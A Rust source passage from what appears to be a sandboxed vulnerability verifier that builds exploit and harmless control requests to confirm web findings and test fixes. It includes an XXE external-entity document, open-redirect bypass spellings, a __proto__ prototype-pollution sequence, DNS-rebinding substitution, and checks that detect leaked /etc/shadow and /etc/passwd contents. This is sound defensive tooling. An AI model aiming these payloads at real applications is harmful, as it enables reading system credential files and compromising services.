/// The probe's own request with a plain, harmless value in place of the payload: the legitimate
/// behavior of the route, which a fix must leave unchanged.
pub fn benign(probe: &Probe) -> Attempt {
    // An invalid placeholder URL commonly exercises only a proxy route's error handler (HTTP 500),
    // which lets a fix that blocks every destination appear to preserve legitimate behavior. Use a
    // stable public URL so an SSRF fix must still demonstrate that ordinary outbound proxying works.
    let value = match probe.class {
        VulnClass::Ssrf => "https://example.com/",
        // A document the endpoint parses normally: a bare placeholder is no XML, so it would only
        // ever exercise the parse-error path, which a fix that rejects every document preserves.
        VulnClass::Xxe => XXE_BENIGN_DOCUMENT,
        // A path on the app: the route must still redirect within it.
        VulnClass::OpenRedirect => BENIGN_REDIRECT,
        // The app's own origin: a same-origin request must still be answered.
        VulnClass::CrossOriginAccess => "http://localhost",
        // A word is a name in code (`'this.product == ' + id`), and one that nobody has declared: the app
        // breaks over it, or never answers.
        VulnClass::CodeInjection => "1",
        _ => ENVELOPE_PLACEHOLDER,
    };
    benign_with_value(probe, value)
}

/// The harmless target of a redirect's benign request.
pub(super) const BENIGN_REDIRECT: &str = "/jsspector";

/// Whether an answer still leads to the harmless target: a redirect whose `Location` names it. Its
/// spelling is the program's own (a base address in front, a query after it, percent-encoding).
pub(super) fn keeps_redirect_target(status: u16, location: &str) -> bool {
    let decoded = location.replace("%2F", "/").replace("%2f", "/");
    (300..400).contains(&status) && decoded.contains(BENIGN_REDIRECT)
}

/// The harmless twin of the XXE request that verified, when its whole body was the document, or held
/// it as an uploaded file: the
/// same route, headers and content type, carrying a well-formed document without a DTD. A raw
/// XML body may need the exact content type its text parser was configured for, which [`place`]
/// cannot know.
pub(super) fn benign_from_verified_xxe(attempt: &Attempt) -> Option<Attempt> {
    let body = attempt.body.as_deref()?;
    let (before, rest) = body.split_at_checked(body.find(XML_START)?)?;
    let (_, after) = rest.split_once(XML_END)?;
    (before.is_empty() || before.starts_with("--")).then(|| Attempt {
        body: Some(format!("{before}{XXE_BENIGN_DOCUMENT}{after}")),
        signal: Signal::InResponse,
        ..attempt.clone()
    })
}

/// The probe's harmless request with a caller-selected value. Fix proof uses a per-session value
/// for stored, second-order flows so a candidate cannot pass by returning a canned placeholder.
pub fn benign_with_value(probe: &Probe, value: &str) -> Attempt {
    place(
        probe,
        probe.method.verb(&probe.entry),
        value,
        Signal::InResponse,
    )
}

/// The probe's request with `value` exactly as it is: in a path parameter it stays one segment, with
/// its slashes encoded.
pub(super) fn with_whole_value(probe: &Probe, value: &str) -> Attempt {
    let mut probe = probe.clone();
    if let Entry::PathParam(name) = &probe.entry {
        let slot = format!("{{{name}}}");
        probe.path = probe.path.replace(&slot, &encode_segment(value));
    }
    benign_with_value(&probe, value)
}

/// The probe's harmless request with the reported value left out: no such parameter, field or
/// header, or the page where the path starts. `None` where a request always carries the value.
pub(super) fn without_value(probe: &Probe) -> Option<Attempt> {
    let mut attempt = benign_with_value(probe, "");
    match &probe.entry {
        Entry::Query(name) => {
            let (path, query) = attempt.target.split_once('?')?;
            let own = in_query(name, "");
            let own = own.split('=').next().unwrap_or_default().to_owned() + "=";
            let others = query.split('&').filter(|pair| !pair.starts_with(&own));
            let others = others.collect::<Vec<_>>().join("&");
            let sep = if others.is_empty() { "" } else { "?" };
            attempt.target = format!("{path}{sep}{others}");
        }
        Entry::Body(Some(name)) if probe.multipart.is_none() && probe.element_body.is_none() => {
            let others = probe.siblings.iter().filter(|(field, _)| field != name);
            let mut others = others.cloned().collect::<Vec<_>>();
            // `{ options: {} }`: what the code reads the field of is there.
            if let Some(around) = nested::around(name)
                && others.iter().all(|(field, _)| *field != around)
            {
                others.push((around, "{}".to_owned()));
            }
            attempt.body = Some(match others.split_first() {
                Some(((field, value), rest)) => {
                    json_object_holding(field, &json_member_value(value), rest)
                }
                None => "{}".to_owned(),
            });
        }
        Entry::Header(name) => attempt.headers.retain(|(header, _)| header != name),
        Entry::Url => {}
        Entry::Body(_) | Entry::PathParam(_) => return None,
    }
    Some(attempt)
}

/// Rebuild a harmless control from the exact request that verified an SSRF finding. Static source
/// analysis can expose a broad `req.url` source even when the winning request actually carried the
/// outbound URL in a query/body/header field. Re-applying [`place`] to that broad probe changes the
/// request shape (`/http://...`) and never reaches the handler. The per-attempt callback token lets
/// us replace only the concrete attacker-controlled value while preserving the route and every
/// sibling field that led to the sink.
pub(super) fn benign_from_verified_ssrf(attempt: &Attempt, value: &str) -> Option<Attempt> {
    replace_verified_ssrf_url(attempt, value, Signal::InResponse)
}

/// The ordinary request to a fixed-upstream proxy route, for a verified SSRF whose attacker-chosen
/// authority rode in the request path itself: a protocol-relative `//host/...` path or an
/// absolute-form request-target. Such a route forwards to an upstream it hard-codes, so there is no
/// harmless URL to substitute for the attacker's; its legitimate behavior is that an ordinary
/// origin-form path still reaches the outbound request. The same verb, query, body and headers are
/// kept, with the path replaced by `/{segment}`.
pub(super) fn fixed_upstream_benign_from_verified_ssrf(
    attempt: &Attempt,
    segment: &str,
) -> Option<Attempt> {
    let Signal::ServiceReached(token) = &attempt.signal else {
        return None;
    };
    let (path, query) = match attempt.target.split_once('?') {
        Some((path, query)) => (path, Some(query)),
        None => (attempt.target.as_str(), None),
    };
    let authority_and_path = path
        .strip_prefix("//")
        .or_else(|| path.strip_prefix("http://"))
        .or_else(|| path.strip_prefix("https://"))?;
    if !authority_and_path.contains(token.as_str()) {
        return None;
    }
    let query = query.map_or_else(String::new, |query| format!("?{query}"));
    Some(Attempt {
        verb: attempt.verb,
        target: format!("/{}{query}", segment.trim_start_matches('/')),
        body: attempt.body.clone(),
        headers: attempt.headers.clone(),
        signal: Signal::InResponse,
    })
}

/// The winning request with its marker token replaced by `fresh` everywhere it appears (path,
/// query, body, headers), and the signal awaiting `fresh`. An application that remembers what it
/// was asked (a monitor that refuses a URL it already stores, a cache, a deduplicating queue)
/// answers a byte-identical replay before ever reaching its sink, so a proof that replays the
/// winner several times would otherwise see the exploit "blocked" by state, not by the change.
/// `None` when the request does not carry its token.
pub(super) fn with_fresh_service_token(attempt: &Attempt, fresh: &str) -> Option<Attempt> {
    let Signal::ServiceReached(token) = &attempt.signal else {
        return None;
    };
    let mut changed = false;
    let mut swap = |text: &str| {
        if text.contains(token.as_str()) {
            changed = true;
            text.replace(token.as_str(), fresh)
        } else {
            text.to_owned()
        }
    };
    let target = swap(&attempt.target);
    let body = attempt.body.as_deref().map(&mut swap);
    let headers = attempt
        .headers
        .iter()
        .map(|(name, value)| (name.clone(), swap(value)))
        .collect();
    changed.then(|| Attempt {
        verb: attempt.verb,
        target,
        body,
        headers,
        signal: Signal::ServiceReached(fresh.to_owned()),
    })
}

/// Preserve the winning request but point its attacker-controlled URL at a public-looking DNS name
/// that the sandbox resolves to its private marker. A correct SSRF fix resolves and rejects that
/// private address at connection time; a hostname-syntax check is bypassed.
pub(super) fn rebinding_from_verified_ssrf(attempt: &Attempt, value: &str) -> Option<Attempt> {
    replace_verified_ssrf_url(attempt, value, attempt.signal.clone())
}

/// The verified request with `url` in the place of its address: as the value, or within the markup that
/// won.
pub(super) fn verified_ssrf_at(
    probe: &Probe,
    attempt: &Attempt,
    canary: &Canary,
    url: &str,
) -> Option<Attempt> {
    if !matches!(probe.page, Some(PageInput::Markup { .. })) {
        return rebinding_from_verified_ssrf(attempt, url);
    }
    let Signal::ServiceReached(token) = &attempt.signal else {
        return None;
    };
    let own = canary.service_url_for_token(token);
    let public = canary.public_service_url_for_token(token);
    let with = |text: &str| {
        let text = page_input::with_address(text, &own, url);
        match &public {
            Some(public) => page_input::with_address(&text, public, url),
            None => text,
        }
    };
    let changed = Attempt {
        target: with(&attempt.target),
        body: attempt.body.as_deref().map(with),
        headers: (attempt.headers.iter())
            .map(|(name, value)| (name.clone(), with(value)))
            .collect(),
        ..attempt.clone()
    };
    (changed != *attempt).then_some(changed)
}

fn replace_verified_ssrf_url(attempt: &Attempt, value: &str, signal: Signal) -> Option<Attempt> {
    let Signal::ServiceReached(token) = &attempt.signal else {
        return None;
    };
    replace_value_containing(attempt, token, value, signal)
}

/// The other spellings of a verified exploit that a repair must stop too: the same request with
/// its value written each other way the class allows, or for a template the whole set of engine
/// delimiters (a repair that rejects `<%=` must not let `{{ }}` through). Empty for a class whose
/// payload has one form.
pub(super) fn sibling_attempts(probe: &Probe, attempt: &Attempt, canary: &Canary) -> Vec<Attempt> {
    if matches!(
        probe.class,
        VulnClass::TemplateInjection
            | VulnClass::Redos
            | VulnClass::UnsafeReflection
            | VulnClass::CrossOriginAccess
            | VulnClass::MassAssignment
            | VulnClass::UnrestrictedUpload
            | VulnClass::JwtForgery
    ) {
        return attempts(probe, canary, 1)
            .into_iter()
            .filter(|sibling| sibling != attempt)
            .collect();
    }
    // The command behind each separator of a shell, a line end too, and in its place in quotes,
    // with the kind of proof that the verified one gave.
    if probe.class == VulnClass::CommandInjection {
        let quoted = Probe {
            cmd_quote: Some('"'),
            ..probe.clone()
        };
        let kind = std::mem::discriminant(&attempt.signal);
        let mut siblings = Vec::new();
        for sibling in [probe, &quoted]
            .map(|probe| attempts(probe, canary, 1))
            .concat()
        {
            let other = std::mem::discriminant(&sibling.signal) == kind && sibling != *attempt;
            if other && !siblings.contains(&sibling) {
                siblings.push(sibling);
            }
        }
        return siblings;
    }
    match &attempt.signal {
        // A repair must also stop a tab after the first `/`: a browser drops it and reads `//host`.
        Signal::RedirectsTo(host) => redirect_spellings(host)
            .into_iter()
            .chain([format!("/\t/{host}/")])
            .map(|value| (value, host.clone()))
            // Past a check that asks for a listed text, only what carries one says something.
            .chain(
                (probe.loose_check.iter())
                    .flat_map(|check| redirects_past(check, &canary.foreign_host())),
            )
            .filter_map(|(value, to)| {
                replace_value_containing(attempt, host, &value, Signal::RedirectsTo(to))
            })
            .filter(|sibling| sibling != attempt)
            .collect(),
        _ => Vec::new(),
    }
}

/// A host outside the app, written the ways a redirect target leaves it: scheme-relative, a
/// backslash a browser reads as a slash, absolute, and a path that a URL parser normalizes to
/// `//host` (which survives a check of the parsed URL's origin when the handler then redirects to
/// its `pathname`).
fn redirect_spellings(host: &str) -> [String; 5] {
    [
        format!("//{host}/"),
        format!("/\\{host}/"),
        format!("https://{host}/"),
        format!("http://{host}/"),
        format!("/.//{host}/"),
    ]
}

/// `attempt` with every query, body and header value that contains `needle` replaced by
/// `value`, carrying `signal`; None when no value contained it.
pub(super) fn replace_value_containing(
    attempt: &Attempt,
    token: &str,
    value: &str,
    signal: Signal,
) -> Option<Attempt> {
    let mut changed = false;

    let target = if let Some((path, query)) = attempt.target.split_once('?') {
        let query = query
            .split('&')
            .map(|part| {
                let Some((name, current)) = part.split_once('=') else {
                    return part.to_owned();
                };
                if current.contains(token) {
                    changed = true;
                    let whole = in_text(&percent_decoded(current), token, value);
                    format!("{name}={}", encode(&whole))
                } else {
                    part.to_owned()
                }
            })
            .collect::<Vec<_>>()
            .join("&");
        format!("{path}?{query}")
    } else {
        attempt.target.clone()
    };

    let body = attempt.body.as_deref().map(|body| {
        if let Ok(mut document) = serde_json::from_str::<serde_json::Value>(body) {
            replace_token_json_strings(&mut document, token, value, &mut changed);
            document.to_string()
        } else {
            replace_token_form_value(body, token, value, &mut changed)
        }
    });
    let headers = attempt
        .headers
        .iter()
        .map(|(name, current)| {
            if current.contains(token) {
                changed = true;
                (name.clone(), value.to_owned())
            } else {
                (name.clone(), current.clone())
            }
        })
        .collect();

    changed.then_some(Attempt {
        verb: attempt.verb,
        target,
        body,
        headers,
        signal,
    })
}

/// The text of a field that holds `token`, with `value` instead: the whole of it, or, where the
/// field is JSON text, the string in it, so that the request differs in nothing else.
fn in_text(text: &str, token: &str, value: &str) -> String {
    match serde_json::from_str::<serde_json::Value>(text) {
        Ok(mut document) if document.is_object() || document.is_array() => {
            replace_token_json_strings(&mut document, token, value, &mut false);
            document.to_string()
        }
        _ => value.to_owned(),
    }
}

fn replace_token_json_strings(
    value: &mut serde_json::Value,
    token: &str,
    replacement: &str,
    changed: &mut bool,
) {
    match value {
        serde_json::Value::String(current) if current.contains(token) => {
            *current = in_text(current, token, replacement);
            *changed = true;
        }
        serde_json::Value::Array(values) => {
            for value in values {
                replace_token_json_strings(value, token, replacement, changed);
            }
        }
        serde_json::Value::Object(values) => {
            for value in values.values_mut() {
                replace_token_json_strings(value, token, replacement, changed);
            }
        }
        _ => {}
    }
}

fn replace_token_form_value(body: &str, token: &str, value: &str, changed: &mut bool) -> String {
    body.split('&')
        .map(|part| {
            let Some((name, current)) = part.split_once('=') else {
                return part.to_owned();
            };
            if current.contains(token) {
                *changed = true;
                let whole = in_text(&percent_decoded(current), token, value);
                format!("{name}={}", encode(&whole))
            } else {
                part.to_owned()
            }
        })
        .collect::<Vec<_>>()
        .join("&")
}

/// A harmless value for the same interpreter/route as a fixed-response proof. Unlike the ordinary
/// functional baseline, this control may itself reach the sink, so it must be valid input there:
/// `0` evaluates harmlessly as JavaScript, `true` is a no-output successful shell command, and a
/// plain placeholder remains appropriate for filesystem reads and every non-interpreter sink.
pub fn response_control(probe: &Probe) -> Attempt {
    let value = match probe.class {
        VulnClass::CodeInjection => "0",
        VulnClass::CommandInjection => "true",
        VulnClass::Xxe => XXE_BENIGN_DOCUMENT,
        _ => ENVELOPE_PLACEHOLDER,
    };
    place(
        probe,
        probe.method.verb(&probe.entry),
        value,
        Signal::InResponse,
    )
}

/// An XML document declaring one external entity that resolves to `uri`, referenced as the root
/// element's whole text.
fn xxe_document(uri: &str) -> String {
    format!("{XML_START}\n<!DOCTYPE jss [<!ENTITY jss SYSTEM \"{uri}\">]>\n<jss>&jss;{XML_END}")
}

/// How each document of the verifier starts and ends.
const XML_START: &str = "<?xml version=\"1.0\"?>";
const XML_END: &str = "</jss>\n";

/// A well-formed document without a DTD: what an XML endpoint's legitimate client sends.
pub(super) const XXE_BENIGN_DOCUMENT: &str = "<?xml version=\"1.0\"?>\n<jss>jsspector</jss>\n";

/// The content types an XML endpoint reads a raw document body as: the XML media types, and the
/// plain text a bare `express.text()` (or `bodyParser.text()`) parses by default.
const XML_BODY_TYPES: [&str; 3] = ["application/xml", "text/xml", "text/plain"];

/// An XML document that is the whole request body (`parseXml(req.body)` behind a text or raw body
/// parser): sent raw, once per content type such a parser may be configured for, never as JSON.
fn xml_body_attempts(
    probe: &Probe,
    verb: &'static str,
    value: &str,
    signal: &Signal,
) -> Vec<Attempt> {
    let base = place(probe, verb, value, signal.clone());
    XML_BODY_TYPES
        .iter()
        .map(|content_type| {
            let mut headers: Vec<(String, String)> = base
                .headers
                .iter()
                .filter(|(name, _)| !name.eq_ignore_ascii_case("Content-Type"))
                .cloned()
                .collect();
            headers.push(("Content-Type".to_owned(), (*content_type).to_owned()));
            Attempt {
                headers,
                ..base.clone()
            }
        })
        .collect()
}

fn place(probe: &Probe, verb: &'static str, value: &str, signal: Signal) -> Attempt {
    let mut target = probe.path.clone();
    let mut body = None;
    let mut headers = Vec::new();
    // A document that is uploaded has a field, if only the first of those that it is tried in.
    let first = uploaded(probe).filter(|_| probe.entry == Entry::Body(None));
    let first = first.and_then(|document| document.fields.first());
    let in_a_file = first.map(|field| Entry::Body(Some(field.clone())));
    match in_a_file.as_ref().unwrap_or(&probe.entry) {
        Entry::Query(name) => {
            let sep = if target.contains('?') { '&' } else { '?' };
            target = format!("{target}{sep}{}", in_query(name, value));
            // The other query parameters the handler requires alongside this one.
            for (key, val) in &probe.siblings {
                target = format!("{target}&{}", in_query(key, val));
            }
        }
        // The document is the whole body (`parseXml(req.body)`): raw XML, never a JSON string.
        Entry::Body(None) if probe.class == VulnClass::Xxe => {
            body = Some(value.to_owned());
            headers.push(("Content-Type".to_owned(), XML_BODY_TYPES[0].to_owned()));
        }
        Entry::Body(name) => {
            if let (Some(field), Some(form)) = (name.as_deref(), probe.multipart.as_ref()) {
                body = Some(multipart_body(probe, form, field, value));
                headers.push((
                    "Content-Type".to_owned(),
                    format!("multipart/form-data; boundary={MULTIPART_BOUNDARY}"),
                ));
            } else {
                body = Some(match (name, &probe.element_body) {
                    // The tainted field is an array of objects: the marker rides under the
                    // sink-reached element property inside a one-element array, with the element
                    // guard properties present so the handler takes the sink branch.
                    (Some(field), Some(element)) => json_array_element_body(
                        field,
                        &element.sink_key,
                        value,
                        &element.required,
                        &probe.siblings,
                    ),
                    // The field under test, plus the other body fields the handler requires.
                    (Some(field), None) => match probe.mcp.as_ref().and_then(|m| m.within.as_ref())
                    {
                        // The tool takes a list or an object here, with the text inside.
                        Some(within) => {
                            json_object_holding(field, &within.holding(value), &probe.siblings)
                        }
                        None => json_object_fields(field, value, &probe.siblings),
                    },
                    (None, _) => json_string(value),
                });
                headers.push(("Content-Type".to_owned(), "application/json".to_owned()));
            }
        }
        Entry::PathParam(name) => {
            target = target.replace(&format!("{{{name}}}"), &encode_path(value));
        }
        Entry::Header(name) => {
            headers.push((name.clone(), header_safe(value)));
            // Other request headers the handler reads and forwards into the outbound request or
            // checks before the sink. Without them the handler errors or rejects before the tainted
            // header reaches the sink (`axios` throws on an outbound header value of `undefined`).
            headers.extend(sibling_headers(probe, name));
        }
        Entry::Url => {
            // A catch-all handler runs only for requests whose path begins with the route's literal
            // prefix: the mount path of a sub-router (`app.use('/css', router)` with `router.get('/*')`)
            // and any fixed leading segments before the wildcard. The handler reads the request path
            // (`req.path`, `req.url`, `req.originalUrl`) and the climbing payload replaces the wildcard
            // tail, so the payload must ride *beneath* that prefix or the request never reaches the
            // handler. A root-level route (`app.get('/*')`) has an empty prefix, so the payload is the
            // whole path with a single leading slash, as before.
            let rest = value.trim_start_matches('/');
            let prefix = route_literal_prefix(&probe.path);
            target = format!("{prefix}/{rest}");
        }
    }
    // Any unfilled `{param}` slot gets its guard-pinned value, or a placeholder, so the route matches.
    target = fill_remaining(&target, &probe.path_fillers);
    if probe.method == Method::Socket {
        let paths = probe.gate_paths.iter();
        headers.extend(paths.map(|path| (SOCKET_PATH.to_owned(), path.clone())));
    }
    // Body fields a guard requires present when the payload rides a different request part: send them
    // as the JSON body so the request passes the guard and reaches the sink.
    if body.is_none()
        && !matches!(probe.entry, Entry::Body(_))
        && (!probe.body_requires.is_empty() || probe.body_object)
    {
        // `json_fields` of an empty list is `{}`: a minimal body object for a handler that forwards the
        // whole `req.body` and guards only its type, merged with any specific guard-required fields.
        body = Some(json_fields(&probe.body_requires));
        if !headers.iter().any(|(name, _)| name == "Content-Type") {
            headers.push(("Content-Type".to_owned(), "application/json".to_owned()));
        }
    }
    Attempt {
        verb,
        target,
        body,
        headers,
        signal,
    }
}

/// Not a header that is sent: a path at which a plain WebSocket server may take the connection.
pub(super) const SOCKET_PATH: &str = "websocket-path";

const MULTIPART_BOUNDARY: &str = "jsspector-form-boundary";
const MULTIPART_FILE_CONTENTS: &str = "jsspector-upload";

/// Encode one verifier attempt as the multipart body the handler's real `Request.formData()` parser
/// expects. The tainted part and ordinary siblings are text; fields that the handler consumes as a
/// `File`/`Blob` receive a harmless named binary part so `.arrayBuffer()`/`.stream()` succeeds before
/// the sink. Field names are mined string literals and filtered again here before entering headers.
fn multipart_body(
    probe: &Probe,
    form: &super::plan::MultipartForm,
    target: &str,
    value: &str,
) -> String {
    let mut parts: Vec<(String, String, bool)> = Vec::new();
    let mut body = String::new();
    if let Some(document) = &form.document {
        if safe_multipart_name(target) {
            body.push_str(&format!(
                "--{MULTIPART_BOUNDARY}\r\nContent-Disposition: form-data; name=\"{target}\"; filename=\"{}\"\r\nContent-Type: text/xml\r\n\r\n{value}\r\n",
                document.name
            ));
        }
    } else {
        for (name, value) in nested::parameters(target, value.into()) {
            if safe_multipart_name(&name) {
                parts.push((name, value, false));
            }
        }
    }
    let target = nested::top(target);
    for field in &form.fields {
        if *field == target || !safe_multipart_name(field) {
            continue;
        }
        let file = form.file_fields.contains(field);
        let value = if file {
            MULTIPART_FILE_CONTENTS.to_owned()
        } else {
            probe
                .siblings
                .iter()
                .find(|(name, _)| name == field)
                .map(|(_, value)| member_words(value))
                .unwrap_or_else(|| "jsspector".to_owned())
        };
        parts.push((field.clone(), value, file));
    }
    for (field, value) in &probe.siblings {
        if *field == target
            || !safe_multipart_name(field)
            || parts.iter().any(|(name, _, _)| name == field)
        {
            continue;
        }
        let file = form.file_fields.contains(field);
        parts.push((
            field.clone(),
            if file {
                MULTIPART_FILE_CONTENTS.to_owned()
            } else {
                member_words(value)
            },
            file,
        ));
    }
    for (name, value, file) in parts {
        body.push_str("--");
        body.push_str(MULTIPART_BOUNDARY);
        body.push_str("\r\nContent-Disposition: form-data; name=\"");
        body.push_str(&name);
        if file {
            body.push_str("\"; filename=\"jsspector-upload.bin\"\r\n");
            body.push_str("Content-Type: application/octet-stream\r\n\r\n");
        } else {
            body.push_str("\"\r\n\r\n");
        }
        body.push_str(&value);
        body.push_str("\r\n");
    }
    body.push_str("--");
    body.push_str(MULTIPART_BOUNDARY);
    body.push_str("--\r\n");
    body
}

fn safe_multipart_name(name: &str) -> bool {
    !name.is_empty()
        && name.len() <= 128
        && name.bytes().all(|byte| {
            byte.is_ascii_alphanumeric() || matches!(byte, b'_' | b'-' | b'.' | b'[' | b']')
        })
}

/// The four requests that prove a nested-write prototype-pollution sink (`obj[outer][inner] = v`) by
/// reading the injected property back off a *fresh* object through the handler itself:
/// - `baseline`: a fresh outer object and the marker key, sent *before* pollution — the key is absent.
/// - `pollute`: the outer key `__proto__` and the marker key, so the write lands on `Object.prototype`.
/// - `probe`: a different fresh outer object and the same marker key, sent *after* pollution — the key
///   is now inherited by every freshly created object, so the handler takes its key-present branch.
/// - `control`: a third fresh outer object and a *different*, never-polluted key — still absent.
///
/// A handler whose sink genuinely pollutes `Object.prototype` answers `probe` differently from both
/// `baseline` (same key, fresh object, pre-pollution) and `control` (fresh object, unpolluted key),
/// while the two unpolluted reads agree. A handler that confines the keys, or one whose sink is a
/// pure write that never reads the property back, answers all reads alike and nothing is reproduced.
#[derive(Debug, Clone)]
pub struct ProtoOracle {
    pub baseline: Attempt,
    pub pollute: Attempt,
    pub probe: Attempt,
    pub control: Attempt,
}

/// Build the read-back prototype-pollution oracle for a probe carrying a [`Probe::proto_pollution`]
/// descriptor, driving the route at `base` (a candidate from [`proto_base_candidates`]). `None` for
/// any other probe.
pub fn proto_pollution_oracle(
    probe: &Probe,
    canary: &Canary,
    nonce: u32,
    base: &str,
) -> Option<ProtoOracle> {
    let pp = probe.proto_pollution.as_ref()?;
    let verb = probe.method.verb(&probe.entry);
    let tok: String = canary
        .token
        .chars()
        .filter(char::is_ascii_alphanumeric)
        .collect();
    // Fresh outer-object selectors (never `__proto__`) and marker property names, all unique per run
    // and per probe so one probe's state never satisfies another's.
    let outer_a = format!("jssppoa{tok}{nonce}");
    let outer_b = format!("jssppob{tok}{nonce}");
    let outer_c = format!("jssppoc{tok}{nonce}");
    let key_m = format!("jssppkm{tok}{nonce}");
    let key_z = format!("jssppkz{tok}{nonce}");
    let make = |outer: &str, inner: &str| proto_request(probe, pp, verb, base, outer, inner);
    Some(ProtoOracle {
        baseline: make(&outer_a, &key_m),
        pollute: make("__proto__", &key_m),
        probe: make(&outer_b, &key_m),
        control: make(&outer_c, &key_z),
    })
}

/// Candidate route bases to drive a prototype-pollution probe against, most specific first. The
/// finding's entry path may carry a mount prefix (`/amp4test/...`) the parent app adds, but the
/// isolated verifier mounts the handler's own router at the root, so the router-relative path is what
/// actually matches there. Produce the full path and each variant with a leading *static* segment
/// stripped (a mount prefix is always static), stopping at the first `{param}` segment; each with and
/// without a trailing slash (an `app.use` mount is often declared with one). A wrong candidate only
/// fails to reach the route and is answered identically for every request, so trying extra ones can
/// never fabricate a reproduction.
pub fn proto_base_candidates(path: &str) -> Vec<String> {
    let mut bases: Vec<String> = Vec::new();
    let mut current = path.trim_end_matches('/').to_owned();
    loop {
        if !current.is_empty() && !bases.contains(&current) {
            bases.push(current.clone());
        }
        // Strip one leading static segment (`/amp4test`), if the next segment is static.
        let rest = current.trim_start_matches('/');
        let Some(slash) = rest.find('/') else { break };
        let first = &rest[..slash];
        if first.is_empty() || first.contains('{') {
            break;
        }
        current = format!("/{}", &rest[slash + 1..]);
    }
    // For each base, offer a trailing-slash variant too.
    let mut out: Vec<String> = Vec::new();
    for base in bases {
        out.push(base.clone());
        out.push(format!("{base}/"));
    }
    out
}

/// One prototype-pollution request: the route `base` with the outer and inner keys placed in the two
/// request inputs the sink's two indices come from. Each key rides a path segment, query parameter,
/// body field or header, as its [`Entry`] says.
fn proto_request(
    probe: &Probe,
    pp: &ProtoPollution,
    verb: &'static str,
    base: &str,
    outer: &str,
    inner: &str,
) -> Attempt {
    let mut target = base.to_owned();
    let mut query: Vec<(String, String)> = Vec::new();
    let mut body_fields: Vec<(String, String)> = Vec::new();
    let mut headers: Vec<(String, String)> = Vec::new();
    for (slot, value) in [(&pp.outer, outer), (&pp.inner, inner)] {
        match slot {
            Entry::PathParam(name) => {
                target = target.replace(&format!("{{{name}}}"), &encode_path(value));
            }
            Entry::Query(name) => query.push((name.clone(), value.to_owned())),
            Entry::Body(Some(name)) => body_fields.push((name.clone(), value.to_owned())),
            Entry::Body(None) | Entry::Url => {
                target = format!("{}/{}", target.trim_end_matches('/'), encode_path(value))
            }
            Entry::Header(name) => headers.push((name.clone(), header_safe(value))),
        }
    }
    for (key, val) in &query {
        let sep = if target.contains('?') { '&' } else { '?' };
        target = format!("{target}{sep}{}={}", encode(key), encode(val));
    }
    target = fill_remaining(&target, &probe.path_fillers);
    let body = (!body_fields.is_empty()).then(|| json_fields(&body_fields));
    if body.is_some() {
        headers.push(("Content-Type".to_owned(), "application/json".to_owned()));
    }
    Attempt {
        verb,
        target,
        body,
        headers,
        signal: Signal::InResponse,
    }
}

/// A JSON object of `fields`. Empty object when there are none.
fn json_fields(fields: &[(String, String)]) -> String {
    let mut out = String::from("{");
    for (i, (key, value)) in fields.iter().enumerate() {
        if i > 0 {
            out.push(',');
        }
        let value = match typed_member(value) {
            Some(typed) => typed.to_string(),
            None => json_string(value),
        };
        out.push_str(&format!("\"{}\":{value}", json_escape(key)));
    }
    out.push('}');
    nested::in_place(out)
}

/// The proof text an `/etc/shadow` read is named by: the root account's entry starts with it.
pub(crate) const SHADOW_ROOT_PREFIX: &str = "root:";

/// Does `body` carry the root entry of an `/etc/shadow` file: `root:`, a password field, then the
/// six aging fields, digits or empty, each closed by a colon (`root:*:19675:0:99999:7:::`, or
/// Alpine's `root:*::0:::::`)? `root:` alone is no proof: stylesheets write `:root:not(...)` and
/// scripts `{root: el}`, and a not-found page whose CSS said `:root:not(` once passed for the file.
pub(crate) fn contains_shadow_root_entry(body: &str) -> bool {
    body.match_indices(SHADOW_ROOT_PREFIX).any(|(at, prefix)| {
        let rest = &body[at + prefix.len()..];
        let Some(end) = rest.find(':') else {
            return false;
        };
        if rest[..end]
            .chars()
            .any(|c| c.is_whitespace() || "\"'<>(){}[];,".contains(c))
        {
            return false;
        }
        let mut fields = rest[end + 1..].split(':');
        (0..6).all(|_| {
            fields
                .next()
                .is_some_and(|field| field.bytes().all(|byte| byte.is_ascii_digit()))
        }) && fields.next().is_some()
    })
}

/// Is the fixed proof text `expected` in `body`? The `/etc/shadow` proof needs the whole root
/// entry (see [`contains_shadow_root_entry`]); any other text is matched as it is.
pub(crate) fn contains_proof_text(body: &str, expected: &str) -> bool {
    if expected == SHADOW_ROOT_PREFIX {
        contains_shadow_root_entry(body)
    } else {
        body.contains(expected)
    }
}

/// Did the app reproduce the finding, given what the sandbox observed for one attempt: the
/// response body, whether the written-marker file appeared, and whether the marker service was
/// reached.
pub fn reproduced(
    attempt: &Attempt,
    canary: &Canary,
    response_body: &str,
    marker_file_exists: bool,
    service_reached: bool,
) -> bool {
    match &attempt.signal {
        Signal::InResponse => response_contains_canary(response_body, &canary.token),
        Signal::ResponseContains(expected) => contains_proof_text(response_body, expected),
        Signal::ComputedResponse { expected, .. } => response_body.contains(expected),
        // The decoded bytes must be the named file's own: `/etc/passwd`'s root entry is fixed, and
        // `root:` alone is the shadow proof's prefix, not text only that file holds.
        Signal::Base64FileRead {
            path,
            encoded_prefix,
            decoded_prefix,
        } => {
            response_body.contains(encoded_prefix)
                || match path.as_str() {
                    "/etc/passwd" => response_body.contains("root:x:0:0:root:"),
                    _ => contains_proof_text(response_body, decoded_prefix),
                }
        }
        Signal::FileWritten(_) => marker_file_exists,
        Signal::ServiceReached(_) | Signal::CommandOutputReached(_) => service_reached,
        Signal::RedirectsTo(host) => redirects_to(response_body, host),
        Signal::CrossOriginCredentialed(origin) => grants_with_credentials(response_body, origin),
        // Timing or a differential between requests, not one body: judged where the request is
        // driven.
        Signal::SlowResponse { .. }
        | Signal::InheritedMember { .. }
        | Signal::PersistedFields { .. }
        | Signal::ServedUpload { .. }
        | Signal::ForgedTokenAccepted(_) => false,
    }
}

/// Whether response headers (one per line) grant exactly `origin` with credentials.
pub(crate) fn grants_with_credentials(headers: &str, origin: &str) -> bool {
    let header = |wanted: &str| {
        headers.lines().find_map(|line| {
            let (name, value) = line.split_once(':')?;
            name.trim()
                .eq_ignore_ascii_case(wanted)
                .then(|| value.trim().to_owned())
        })
    };
    header("access-control-allow-origin")
        .is_some_and(|granted| granted.eq_ignore_ascii_case(origin))
        && header("access-control-allow-credentials")
            .is_some_and(|value| value.eq_ignore_ascii_case("true"))
}

/// Whether response headers (one per line, as `curl --dump-header` or the verifier writes them)
/// carry a `Location` that leaves the app for `host`.
pub(crate) fn redirects_to(headers: &str, host: &str) -> bool {
    headers.lines().any(|line| {
        let Some((name, value)) = line.split_once(':') else {
            return false;
        };
        name.trim().eq_ignore_ascii_case("location")
            && redirect_host(value).is_some_and(|target| target.eq_ignore_ascii_case(host))
    })
}

/// The host a browser goes to when a response from this app redirects to `location`, when that
